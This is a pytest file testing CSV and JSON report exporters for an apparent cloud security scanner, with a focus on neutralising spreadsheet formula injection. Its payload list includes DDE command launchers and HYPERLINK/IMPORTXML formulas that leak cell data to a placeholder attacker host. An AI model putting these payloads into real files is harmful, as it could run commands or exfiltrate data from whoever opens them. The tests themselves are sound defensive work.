"""Report exporters: pure functions, no network, no disk."""

from __future__ import annotations

import csv
import io
import json
from datetime import UTC, datetime, timedelta, timezone

import pytest

from app.core.models import Remediation, ScanMode, ScanResult, ScanSummary
from app.reporting import CSV_COLUMNS, export_csv, export_json
from app.reporting.csv_exporter import neutralize_formula

BOM = b"\xef\xbb\xbf"
STARTED = datetime(2026, 12, 4, 8, 15, tzinfo=UTC)

# Real-world CSV/formula injection payloads (OWASP, public DDE research).
INJECTION_PAYLOADS = [
    "=cmd|'/c calc'!A1",
    "@SUM(1+1)*cmd|'/c calc'!A1",
    "+cmd|'/c calc'!A1",
    "-2+3+cmd|'/c calc'!A1",
    '=HYPERLINK("https://attacker.invalid/?leak="&A1,"Click for details")',
    "=IMPORTXML(CONCAT(\"https://attacker.invalid/?\",A2),\"//a\")",
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
    "   =1+1",
    "\uff1d1+1",  # full-width equals sign
]


@pytest.fixture
def make_result(make_finding):
    def _factory(findings=None, **overrides):
        findings = [make_finding()] if findings is None else findings
        data = {
            "mode": ScanMode.DEMO,
            "started_at": STARTED,
            "finished_at": STARTED + timedelta(seconds=2),
            "account_id": "000000000000",
            "regions": ["us-east-1"],
            "findings": findings,
            "summary": ScanSummary.from_findings(findings, score=50.0),
        }
        data.update(overrides)
        return ScanResult(**data)

    return _factory


def parse_csv(payload: bytes) -> list[list[str]]:
    assert payload.startswith(BOM)
    text = payload.decode("utf-8-sig")
    return list(csv.reader(io.StringIO(text, newline="")))


def as_dicts(payload: bytes) -> list[dict[str, str]]:
    header, *rows = parse_csv(payload)
    return [dict(zip(header, row, strict=True)) for row in rows]


# --- CSV structure -------------------------------------------------------------------


def test_csv_header_has_the_documented_columns_in_order(make_result):
    header = parse_csv(export_csv(make_result()))[0]
    assert header == [
        "finding_id", "check_id", "title", "severity", "status", "service",
        "resource_id", "resource_type", "resource_arn", "region", "account_id",
        "description", "remediation_summary", "remediation_cli",
        "false_positive_note", "detected_at",
    ]
    assert tuple(header) == CSV_COLUMNS


def test_csv_has_one_row_per_finding_in_result_order(make_result, make_finding):
    findings = [make_finding(resource_id=f"bucket-{i}") for i in (3, 1, 2)]
    rows = as_dicts(export_csv(make_result(findings)))
    assert [r["resource_id"] for r in rows] == ["bucket-3", "bucket-1", "bucket-2"]
    assert all(len(r) == len(CSV_COLUMNS) for r in rows)


def test_csv_output_is_deterministic(make_result):
    result = make_result()
    assert export_csv(result) == export_csv(result)


def test_csv_with_no_findings_has_only_the_header(make_result):
    assert parse_csv(export_csv(make_result(findings=[]))) == [list(CSV_COLUMNS)]


def test_csv_maps_every_field(make_result, make_finding):
    finding = make_finding(
        resource_arn="arn:aws:s3:::demo-bucket",
        region="us-east-1",
        account_id="000000000000",
        remediation=Remediation(summary="Enable BPA.", cli_command="aws s3api get-bucket-acl"),
        false_positive_note="Public by design.",
        detected_at=STARTED,
    )
    row = as_dicts(export_csv(make_result([finding])))[0]
    assert row == {
        "finding_id": finding.finding_id,
        "check_id": "CG-S3-001",
        "title": finding.title,
        "severity": "HIGH",
        "status": "FAIL",
        "service": "s3",
        "resource_id": "demo-bucket",
        "resource_type": "AWS::S3::Bucket",
        "resource_arn": "arn:aws:s3:::demo-bucket",
        "region": "us-east-1",
        "account_id": "000000000000",
        "description": finding.description,
        "remediation_summary": "Enable BPA.",
        "remediation_cli": "aws s3api get-bucket-acl",
        "false_positive_note": "Public by design.",
        "detected_at": "2026-12-04T08:15:00Z",
    }


def test_csv_missing_optional_values_are_empty_cells(make_result):
    row = as_dicts(export_csv(make_result()))[0]
    assert row["resource_arn"] == row["region"] == row["remediation_cli"] == ""


def test_csv_detected_at_is_converted_to_utc(make_result, make_finding):
    brasilia = timezone(timedelta(hours=-3))
    finding = make_finding(detected_at=datetime(2026, 12, 4, 5, 15, tzinfo=brasilia))
    assert as_dicts(export_csv(make_result([finding])))[0]["detected_at"] == "2026-12-04T08:15:00Z"


# --- CSV escaping, encoding ------------------------------------------------------------


@pytest.mark.parametrize(
    "description",
    [
        "port 22, 3389 and 5432 open",
        'rule named "allow all"',
        "line one\nline two",
        "windows\r\nline break",
        'mixed, "quoted"\nand multi-line, ok',
    ],
)
def test_csv_escapes_commas_quotes_and_line_breaks(make_result, make_finding, description):
    payload = export_csv(make_result([make_finding(description=description)]))
    rows = parse_csv(payload)
    assert len(rows) == 2  # header + one finding: embedded breaks did not split the row
    assert len(rows[1]) == len(CSV_COLUMNS)
    assert dict(zip(rows[0], rows[1], strict=True))["description"] == description


def test_csv_quotes_every_field(make_result):
    lines = export_csv(make_result()).decode("utf-8-sig").split("\r\n")
    assert lines[0].startswith('"finding_id","check_id"')
    assert lines[1].startswith('"')


def test_csv_uses_crlf_line_endings(make_result):
    assert export_csv(make_result()).decode("utf-8-sig").endswith("\r\n")


def test_csv_starts_with_utf8_bom_exactly_once(make_result):
    payload = export_csv(make_result())
    assert payload.startswith(BOM)
    assert payload.count(BOM) == 1


def test_csv_keeps_accented_text(make_result, make_finding):
    text = "Configuração pública: ação necessária (região São Paulo)"
    payload = export_csv(make_result([make_finding(description=text, title="Exposição")]))
    assert text.encode("utf-8") in payload
    row = as_dicts(payload)[0]
    assert row["description"] == text
    assert row["title"] == "Exposição"


# --- CSV injection -----------------------------------------------------------------------


@pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
def test_neutralize_formula_prefixes_dangerous_values(payload):
    assert neutralize_formula(payload) == "'" + payload


@pytest.mark.parametrize(
    "value",
    ["", "demo-bucket", "sg-0a1b2c3d", "a=b", "x+y", "user@example.invalid", "arn:aws:s3:::b",
     "2026-12-04T08:15:00Z", "'already quoted"],
)
def test_neutralize_formula_leaves_safe_values_unchanged(value):
    assert neutralize_formula(value) == value


@pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
@pytest.mark.parametrize(
    "field",
    ["resource_id", "title", "description", "resource_arn", "region", "account_id",
     "false_positive_note", "resource_type"],
)
def test_csv_neutralizes_injection_in_attacker_controllable_fields(
    make_result, make_finding, field, payload
):
    rows = as_dicts(export_csv(make_result([make_finding(**{field: payload})])))
    cell = rows[0][field]
    assert cell == "'" + payload  # shown as text, original content preserved after the quote


@pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
def test_csv_neutralizes_injection_in_remediation(make_result, make_finding, payload):
    finding = make_finding(remediation=Remediation(summary=payload, cli_command=payload))
    row = as_dicts(export_csv(make_result([finding])))[0]
    assert row["remediation_summary"] == row["remediation_cli"] == "'" + payload


@pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
def test_csv_service_column_is_neutralized(make_result, make_finding, payload):
    # service is normalized (strip + lower) by the model before export
    finding = make_finding(service=payload)
    cell = as_dicts(export_csv(make_result([finding])))[0]["service"]
    assert cell == "'" + finding.service


def test_no_csv_cell_starts_with_a_formula_trigger(make_result, make_finding):
    findings = [
        make_finding(resource_id=p, description=p, title=p, resource_arn=p)
        for p in INJECTION_PAYLOADS
    ]
    for row in parse_csv(export_csv(make_result(findings))):
        for cell in row:
            assert not cell or cell[0] not in "=+-@\t\r\n\uff1d\uff0b\uff0d\uff20", cell
            assert not cell.lstrip() or cell.lstrip()[0] not in "=+-@", cell


# --- JSON --------------------------------------------------------------------------------


def test_json_round_trips_to_an_equal_scan_result(make_result, make_finding):
    result = make_result([make_finding(), make_finding(resource_id="other", detected_at=STARTED)])
    reloaded = ScanResult.model_validate_json(export_json(result))
    assert reloaded == result
    assert [f.finding_id for f in reloaded.findings] == [f.finding_id for f in result.findings]


def test_json_is_indented_utf8_with_utc_iso_timestamps(make_result, make_finding):
    finding = make_finding(description="Ação necessária", detected_at=STARTED)
    payload = export_json(make_result([finding]))
    assert "Ação necessária".encode() in payload  # not \u-escaped
    assert payload.startswith(b"{\n  ")
    document = json.loads(payload)
    assert document["started_at"] == "2026-12-04T08:15:00Z"
    assert document["finished_at"] == "2026-12-04T08:15:02Z"
    assert document["findings"][0]["detected_at"] == "2026-12-04T08:15:00Z"
    assert document["findings"][0]["finding_id"] == finding.finding_id
    assert document["duration_seconds"] == 2.0


def test_json_keeps_values_unaltered(make_result, make_finding):
    payload = "=cmd|'/c calc'!A1"
    document = json.loads(export_json(make_result([make_finding(resource_id=payload)])))
    # JSON is not opened by spreadsheets: evidence must stay exactly as collected.
    assert document["findings"][0]["resource_id"] == payload
